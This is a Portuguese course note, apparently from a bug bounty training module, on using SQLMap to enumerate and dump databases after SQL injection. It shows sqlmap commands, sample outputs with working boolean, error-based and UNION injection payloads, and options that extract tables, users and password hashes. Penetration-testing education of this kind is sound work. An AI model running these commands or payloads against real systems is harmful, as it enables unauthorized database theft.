---
tipo: curso
notion_id: 1c3b843c69aa81fa8d6ef16beca644f0
fonte_url: https://app.notion.com/p/1c3b843c69aa81fa8d6ef16beca644f0
titulo_original: Database Enumeration
caminho_original:
- GDS Defence
- Conteúdo
- Cursos
- Cursos
- Bug Bounty Course
- Bug Bounty Hunter Courses Notes
- SQLMap Essentials
- SQLMap Notes
tags_originais:
- Database Enumeration
ultima_edicao_origem: '2025-03-27T17:41:19.188Z'
tags:
- area/red-team-e-avaliacao-de-seguranca
- tipo/curso
- origem/gds-defence
- estudo/aula
- tema/seguranca-web
estado_importacao: completa
fonte_exportacao: 99 - Anexos/GDS Defence/Conteúdo/Cursos/Cursos/Bug Bounty Course/Bug Bounty Hunter Courses Notes/SQLMap Essentials/SQLMap Notes/Database Enumeration 1c3b843c69aa81fa8d6ef16beca644f0.md
cobertura_conteudo: completa
responsavel: gds_area_14
revisao_tecnica: pendente
estado_pendencia: em_revisao
pendencias:
- Revisar precisão técnica, atualização e correspondência com a fonte antes do fechamento.
papel_estudo: aula
curso: Bug Bounty Course
modulo: SQLMap Essentials
---
# Database Enumeration

[[14 - Red Team e avaliação de segurança/Cursos/Bug Bounty Course/00 - Curso - Bug Bounty Course#SQLMap Essentials|Bug Bounty Course]]

Tags: Database Enumeration
Página: 7

### Enumeração de Dados com SQLMap

A enumeração representa a parte central de um ataque de injeção SQL, que ocorre logo após a detecção e confirmação bem-sucedida da vulnerabilidade SQLi no alvo. Ela consiste na busca e recuperação (ou seja, exfiltração) de todas as informações disponíveis do banco de dados vulnerável.

### Exfiltração de Dados com SQLMap

Para tal propósito, o SQLMap possui um conjunto predefinido de consultas para todos os SGBDs suportados, onde cada entrada representa o SQL que deve ser executado no alvo para recuperar o conteúdo desejado. Por exemplo, os trechos do arquivo `queries.xml` para o SGBD MySQL podem ser vistos abaixo:

```xml
<?xml version="1.0" encoding="UTF-8"?>

<root>
    <dbms value="MySQL">
        <!-- http://dba.fyicenter.com/faq/mysql/Difference-between-CHAR-and-NCHAR.html -->
        <cast query="CAST(%s AS NCHAR)"/>
        <length query="CHAR_LENGTH(%s)"/>
        <isnull query="IFNULL(%s,' ')"/>
        <!-- ...SNIP... -->
        <banner query="VERSION()"/>
        <current_user query="CURRENT_USER()"/>
        <current_db query="DATABASE()"/>
        <hostname query="@@HOSTNAME"/>
        <table_comment query="SELECT table_comment FROM INFORMATION_SCHEMA.TABLES WHERE table_schema='%s' AND table_name='%s'"/>
        <column_comment query="SELECT column_comment FROM INFORMATION_SCHEMA.COLUMNS WHERE table_schema='%s' AND table_name='%s' AND column_name='%s'"/>
        <is_dba query="(SELECT super_priv FROM mysql.user WHERE user='%s' LIMIT 0,1)='Y'"/>
        <check_udf query="(SELECT name FROM mysql.func WHERE name='%s' LIMIT 0,1)='%s'"/>
        <users>
            <inband query="SELECT grantee FROM INFORMATION_SCHEMA.USER_PRIVILEGES" query2="SELECT user FROM mysql.user" query3="SELECT username FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS"/>
            <blind query="SELECT DISTINCT(grantee) FROM INFORMATION_SCHEMA.USER_PRIVILEGES LIMIT %d,1" query2="SELECT DISTINCT(user) FROM mysql.user LIMIT %d,1" query3="SELECT DISTINCT(username) FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS LIMIT %d,1" count="SELECT COUNT(DISTINCT(grantee)) FROM INFORMATION_SCHEMA.USER_PRIVILEGES" count2="SELECT COUNT(DISTINCT(user)) FROM mysql.user" count3="SELECT COUNT(DISTINCT(username)) FROM DATA_DICTIONARY.CUMULATIVE_USER_STATS"/>
        </users>
        <!-- ...SNIP... -->
    </dbms>
</root>
```

Por exemplo, se um usuário deseja recuperar o "banner" (opção `--banner`) para o alvo baseado no MySQL, a consulta `VERSION()` será usada para tal propósito. Para recuperar o nome do usuário atual (opção `--current-user`), a consulta `CURRENT_USER()` será utilizada.

Outro exemplo é a recuperação de todos os nomes de usuários (ou seja, a tag `<users>`). Existem duas consultas usadas, dependendo da situação. A consulta marcada como `inband` é usada em todas as situações não-blind (ou seja, SQLi baseada em UNION e em erros), onde os resultados da consulta podem ser esperados dentro da própria resposta. A consulta marcada como `blind`, por outro lado, é usada para todas as situações blind, onde os dados devem ser recuperados linha por linha, coluna por coluna e bit a bit.

### Enumeração Básica de Dados do Banco

Geralmente, após a detecção bem-sucedida de uma vulnerabilidade SQLi, podemos começar a enumeração dos detalhes básicos do banco de dados, como o nome do host do alvo vulnerável (`--hostname`), nome do usuário atual (`--current-user`), nome do banco de dados atual (`--current-db`) ou hashes de senha (`--passwords`). O SQLMap pulará a detecção de SQLi se já tiver sido identificada anteriormente e começará diretamente o processo de enumeração do SGBD.

A enumeração geralmente começa com a recuperação das informações básicas:

- Versão do banco de dados (opção `-banner`)
- Nome do usuário atual (opção `-current-user`)
- Nome do banco de dados atual (opção `-current-db`)
- Verificação se o usuário atual possui direitos DBA (administrador).

O comando SQLMap que faz tudo isso é:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --banner --current-user --current-db --is-dba
```

```
        ___
       __H__
 ___ ___[']_____ ___ ___  {1.4.9}
|_ -| . [']     | .'| . |
|___|_  [.]_|_|_|__,|  _|
      |_|V...       |_|   http://sqlmap.org

[*] starting @ 13:30:57 /2020-09-17/

[13:30:57] [INFO] resuming back-end DBMS 'mysql'
[13:30:57] [INFO] testing connection to the target URL
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: id (GET)
    Type: boolean-based blind
    Title: AND boolean-based blind - WHERE or HAVING clause
    Payload: id=1 AND 5134=5134

    Type: error-based
    Title: MySQL >= 5.0 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (FLOOR)
    Payload: id=1 AND (SELECT 5907 FROM(SELECT COUNT(*),CONCAT(0x7170766b71,(SELECT (ELT(5907=5907,1))),0x7178707671,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)

    Type: UNION query
    Title: Generic UNION query (NULL) - 3 columns
    Payload: id=1 UNION ALL SELECT NULL,NULL,CONCAT(0x7170766b71,0x7a76726a6442576667644e6b476e577665615168564b7a696a6d4646475159716f784f5647535654,0x7178707671)-- -
---
[13:30:57] [INFO] the back-end DBMS is MySQL
[13:30:57] [INFO] fetching banner
web application technology: PHP 5.2.6, Apache 2.2.9
back-end DBMS: MySQL >= 5.0
banner: '5.1.41-3~bpo50+1'
[13:30:58] [INFO] fetching current user
current user: 'root@%'
[13:30:58] [INFO] fetching current database
current database: 'testdb'
[13:30:58] [INFO] testing if current user is DBA
[13:30:58] [INFO] fetching current user
current user is DBA: True
[13:30:58] [INFO] fetched data logged to text files under '/home/user/.local/share/sqlmap/output/www.example.com'

[*] ending @ 13:30:58 /2020-09-17/
```

A partir do exemplo acima, podemos ver que a versão do banco de dados é bastante antiga (MySQL 5.1.41 - de novembro de 2009), e o nome do usuário atual é `root`, enquanto o nome do banco de dados atual é `testdb`.

Nota: O usuário 'root' no contexto do banco de dados na grande maioria dos casos não tem nenhuma relação com o usuário do SO "root", além de representar o usuário privilegiado dentro do contexto do SGBD. Isso basicamente significa que o usuário do banco de dados não deve ter nenhuma restrição dentro do contexto do banco de dados, enquanto as permissões do SO (por exemplo, escrita em sistema de arquivos em local arbitrário) devem ser minimizadas, pelo menos nas implementações recentes. O mesmo princípio se aplica ao papel genérico de 'DBA'.

### Enumeração de Tabelas

Na maioria dos cenários comuns, após encontrar o nome do banco de dados atual (ou seja, `testdb`), a recuperação dos nomes das tabelas seria feita usando a opção `--tables` e especificando o nome do banco de dados com `-D testdb`, da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --tables -D testdb
```

```
...SNIP...
[13:59:24] [INFO] fetching tables for database: 'testdb'
Database: testdb
[4 tables]
+---------------+
| member        |
| data          |
| international |
| users         |
+---------------+
```

Após identificar o nome da tabela de interesse, a recuperação do seu conteúdo pode ser feita usando a opção `--dump` e especificando o nome da tabela com `-T users`, da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb
```

```
...SNIP...
Database: testdb

Table: users
[4 entries]
+----+--------+------------+
| id | name   | surname    |
+----+--------+------------+
| 1  | luther | blisset    |
| 2  | fluffy | bunny      |
| 3  | wu     | ming       |
| 4  | NULL   | nameisnull |
+----+--------+------------+

[14:07:18] [INFO] table 'testdb.users' dumped to CSV file '/home/user/.local/share/sqlmap/output/www.example.com/dump/testdb/users.csv'
```

A saída do console mostra que a tabela foi despejada em formato CSV para um arquivo local, `users.csv`.

Dica: Além do CSV padrão, podemos especificar o formato de saída com a opção `--dump-format` para HTML ou SQLite, para investigar posteriormente o DB em um ambiente SQLite.

![[99 - Anexos/GDS Defence/attachments/c3c0ef96-71b0-498c-9ec0-90b6ec895354/Untitled.png]]

### Enumeração de Tabelas/linhas

Ao lidar com grandes tabelas com muitas colunas e/ou linhas, podemos especificar as colunas (por exemplo, apenas as colunas `name` e `surname`) com a opção `-C`, da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb -C name,surname
```

```
...SNIP...
Database: testdb

Table: users
[4 entries]
+--------+------------+
| name   | surname    |
+--------+------------+
| luther | blisset    |
| fluffy | bunny      |
| wu     | ming       |
| NULL   | nameisnull |
+--------+------------+
```

Para restringir as linhas com base em seus números ordinais dentro da tabela, podemos especificar as linhas com as opções `--start` e `--stop` (por exemplo, começar a partir da 2ª até a 3ª entrada), da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --start=2 --stop=3
```

```
...SNIP...
Database: testdb

Table: users
[2 entries]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
| 3  | wu     | ming    |
+----+--------+---------+
```

### Enumeração Condicional

Se houver a necessidade de recuperar certas linhas com base em uma condição `WHERE` conhecida (por exemplo, `name LIKE 'f%'`), podemos usar a opção `--where`, da seguinte forma:

```bash
Gabriel D@htb[/htb]$ sqlmap -u "http://www.example.com/?id=1" --dump -T users -D testdb --where="name LIKE 'f%'
```

```
...SNIP...
Database: testdb

Table: users
[1 entry]
+----+--------+---------+
| id | name   | surname |
+----+--------+---------+
| 2  | fluffy | bunny   |
+----+--------+---------+
```

### Enumeração Completa do Banco de Dados

Em vez de recuperar o conteúdo por tabela individualmente, podemos recuperar todas as tabelas dentro do banco de dados de interesse, pulando o uso da opção `-T` completamente (ou seja, `--dump -D testdb`). Ao simplesmente usar o switch `--dump` sem especificar uma tabela com `-T`, todo o conteúdo do banco de dados atual será recuperado. Quanto ao switch `--dump-all`, todo o conteúdo de todos os bancos de dados será recuperado.

Nesses casos, é aconselhável incluir o switch `--exclude-sysdbs` (por exemplo, `--dump-all --exclude-sysdbs`), o que instruirá o SQLMap a pular a recuperação de conteúdo de bancos de dados do sistema, já que geralmente não é de grande interesse para pentesters.
